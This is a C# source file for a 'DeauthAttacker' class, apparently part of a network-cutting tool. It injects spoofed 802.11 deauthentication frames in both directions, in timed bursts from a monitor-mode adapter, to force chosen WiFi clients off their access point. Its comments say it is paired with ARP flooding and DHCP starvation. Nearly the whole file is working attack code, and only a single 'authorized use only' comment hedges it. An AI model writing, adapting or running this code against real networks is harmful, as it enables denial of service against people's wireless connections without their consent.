using System.Net.NetworkInformation;
using PacketDotNet;
using PacketDotNet.Ieee80211;
using SharpPcap;
using SharpPcap.LibPcap;

namespace NetWarden.Core.Services;

/// <summary>
/// Implements the Deauthentication Attack — the "Nuclear Option".
///
/// This service sends spoofed IEEE 802.11 Deauthentication frames to forcibly
/// disconnect WiFi clients from their access point. It is the most aggressive
/// cutting strategy and is engaged automatically (on top of ARP flooding and
/// DHCP starvation) when the active link is WiFi.
///
/// How it works
/// ============
/// 1. The adapter is opened in MONITOR mode with the RadioTap link-layer type
///    so raw 802.11 management frames can be injected.
/// 2. For each targeted client two deauth frames are sent per burst:
///    - AP → Client  (spoofed as the AP, telling the client to disconnect)
///    - Client → AP  (spoofed as the client, telling the AP to drop the client)
///    Sending both directions is necessary because modern drivers/APs often
///    ignore single-direction deauths.
/// 3. Reason code 3 (Leaving / "Deauthenticated because sending STA is leaving")
///    is used — the most universally accepted reason.
///
/// Requirements
/// ============
/// * The wireless adapter MUST support monitor mode and raw frame injection.
///   Not all adapters do (especially on Windows). On Linux, the adapter must
///   already be in monitor mode (e.g. via `iw dev wlan0 set type monitor`) OR
///   the application must have CAP_NET_ADMIN.
/// * The BSSID (AP MAC) is obtained from <see cref="HostInfo.GatewayMac"/>,
///   which is resolved during startup by the existing ARP gateway lookup.
///
/// Graceful degradation
/// ====================
/// If the adapter does not support monitor mode, opening the device will throw.
/// <see cref="DeauthAttacker"/> catches this and sets
/// <see cref="IsMonitorModeSupported"/> to false. The caller (Killer) checks
/// this flag and logs the fallback. The other two strategies (ARP + DHCP) keep
/// running regardless.
///
/// AUTHORIZED USE ONLY — sending deauth frames on networks you do not own or
/// are not authorized to test is illegal in most jurisdictions.
/// </summary>
internal class DeauthAttacker : IDisposable
{
    private readonly DeviceManager _deviceManager;
    private LibPcapLiveDevice? _monitorDevice;
    private CancellationTokenSource? _cts;

    /// <summary>
    /// True if the adapter was successfully opened in monitor mode.
    /// False if monitor mode is unsupported (graceful degradation).
    /// </summary>
    public bool IsMonitorModeSupported { get; private set; } = true;

    /// <summary>Whether the deauth flood loop is currently running.</summary>
    public bool IsAttacking { get; private set; }

    // Tune these to balance aggressiveness vs. noise.
    private const int FramesPerClientPerBurst = 5;
    private static readonly TimeSpan BurstInterval = TimeSpan.FromMilliseconds(200);

    private static readonly PhysicalAddress BroadcastMac =
        new(new byte[] { 0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF });

    public DeauthAttacker(DeviceManager deviceManager)
    {
        _deviceManager = deviceManager;
    }

    /// <summary>
    /// Starts the deauthentication flood for a specific <paramref name="targetMac"/>.
    /// If the service is already running for another target, the new target is
    /// added to the active set by stopping and restarting with the full client
    /// list — callers should use <see cref="StartForClients"/> instead when
    /// multiple clients are cut simultaneously.
    /// </summary>
    public void Start(PhysicalAddress targetMac, PhysicalAddress? bssid = null)
    {
        StartForClients(new[] { targetMac }, bssid);
    }

    /// <summary>
    /// Starts (or restarts) the deauth flood for all supplied
    /// <paramref name="targets"/>. Safe to call while already running.
    /// </summary>
    public void StartForClients(IEnumerable<PhysicalAddress> targets, PhysicalAddress? bssid = null)
    {
        Stop(); // stop any existing loop cleanly

        var targetList = targets.ToList();
        if (targetList.Count == 0) return;

        var apMac = bssid ?? HostInfo.GatewayMac;
        if (apMac is null) return; // no gateway MAC yet — skip

        if (!TryOpenMonitorDevice())
        {
            IsMonitorModeSupported = false;
            return;
        }

        IsAttacking = true;
        _cts = new CancellationTokenSource();
        var token = _cts.Token;

        Task.Run(async () =>
        {
            while (!token.IsCancellationRequested)
            {
                try
                {
                    foreach (var target in targetList)
                    {
                        for (int i = 0; i < FramesPerClientPerBurst && !token.IsCancellationRequested; i++)
                        {
                            SendDeauthPair(apMac, target);
                        }
                    }
                }
                catch { /* best-effort; transient injection errors are ignored */ }

                try { await Task.Delay(BurstInterval, token); }
                catch (TaskCanceledException) { break; }
            }
        }, token);
    }

    /// <summary>Stops the deauth flood and releases the monitor-mode handle.</summary>
    public void Stop()
    {
        if (!IsAttacking) return;
        IsAttacking = false;

        _cts?.Cancel();
        _cts?.Dispose();
        _cts = null;

        try { _monitorDevice?.Close(); } catch { }
        try { _monitorDevice?.Dispose(); } catch { }
        _monitorDevice = null;
    }

    // -------------------------------------------------------------------------
    // Frame construction
    // -------------------------------------------------------------------------

    /// <summary>
    /// Sends a bidirectional deauth pair:
    ///   AP → Client  (tells the client it is being deauthenticated)
    ///   Client → AP  (tells the AP the client is leaving)
    /// </summary>
    private void SendDeauthPair(PhysicalAddress apMac, PhysicalAddress clientMac)
    {
        if (_monitorDevice is null) return;

        // Direction 1: spoofed AP → target client
        var frame1 = BuildDeauthFrame(
            source: apMac,
            destination: clientMac,
            bssid: apMac,
            reason: ReasonCode.Leaving);

        // Direction 2: spoofed client → AP
        var frame2 = BuildDeauthFrame(
            source: clientMac,
            destination: apMac,
            bssid: apMac,
            reason: ReasonCode.Leaving);

        _monitorDevice.SendPacket(frame1);
        _monitorDevice.SendPacket(frame2);
    }

    /// <summary>
    /// Builds a RadioTap-encapsulated 802.11 Deauthentication frame.
    /// </summary>
    private static ReadOnlySpan<byte> BuildDeauthFrame(
        PhysicalAddress source,
        PhysicalAddress destination,
        PhysicalAddress bssid,
        ReasonCode reason)
    {
        var deauth = new DeauthenticationFrame(source, destination, bssid)
        {
            Reason = reason,
            AppendFcs = false   // let the driver/firmware append the FCS
        };

        var radio = new RadioPacket();
        radio.Add(new RateRadioTapField(1.0)); // 1 Mbps — lowest rate, widest reach
        radio.PayloadPacket = deauth;
        radio.UpdateCalculatedValues();

        return radio.Bytes;
    }

    // -------------------------------------------------------------------------
    // Monitor-mode device management
    // -------------------------------------------------------------------------

    /// <summary>
    /// Attempts to open a new capture handle on the same physical interface in
    /// monitor mode with the RadioTap link-layer type required for raw 802.11
    /// frame injection. Returns false if the adapter does not support it.
    /// </summary>
    private bool TryOpenMonitorDevice()
    {
        try
        {
            var baseDevice = _deviceManager.GetDevice();
            _monitorDevice = new LibPcapLiveDevice(baseDevice.Interface);

            var config = new DeviceConfiguration
            {
                Mode = DeviceModes.Promiscuous,
                ReadTimeout = 1000,
                Monitor = MonitorMode.Active,
                LinkLayerType = LinkLayers.Ieee80211RadioTap
            };

            _monitorDevice.Open(config);
            return true;
        }
        catch (Exception ex) when (
            ex is PcapException ||
            ex is InvalidOperationException ||
            ex is NotSupportedException)
        {
            // Monitor mode not supported on this adapter/platform.
            try { _monitorDevice?.Dispose(); } catch { }
            _monitorDevice = null;
            return false;
        }
    }

    public void Dispose()
    {
        GC.SuppressFinalize(this);
        Stop();
        _cts?.Dispose();
    }
}
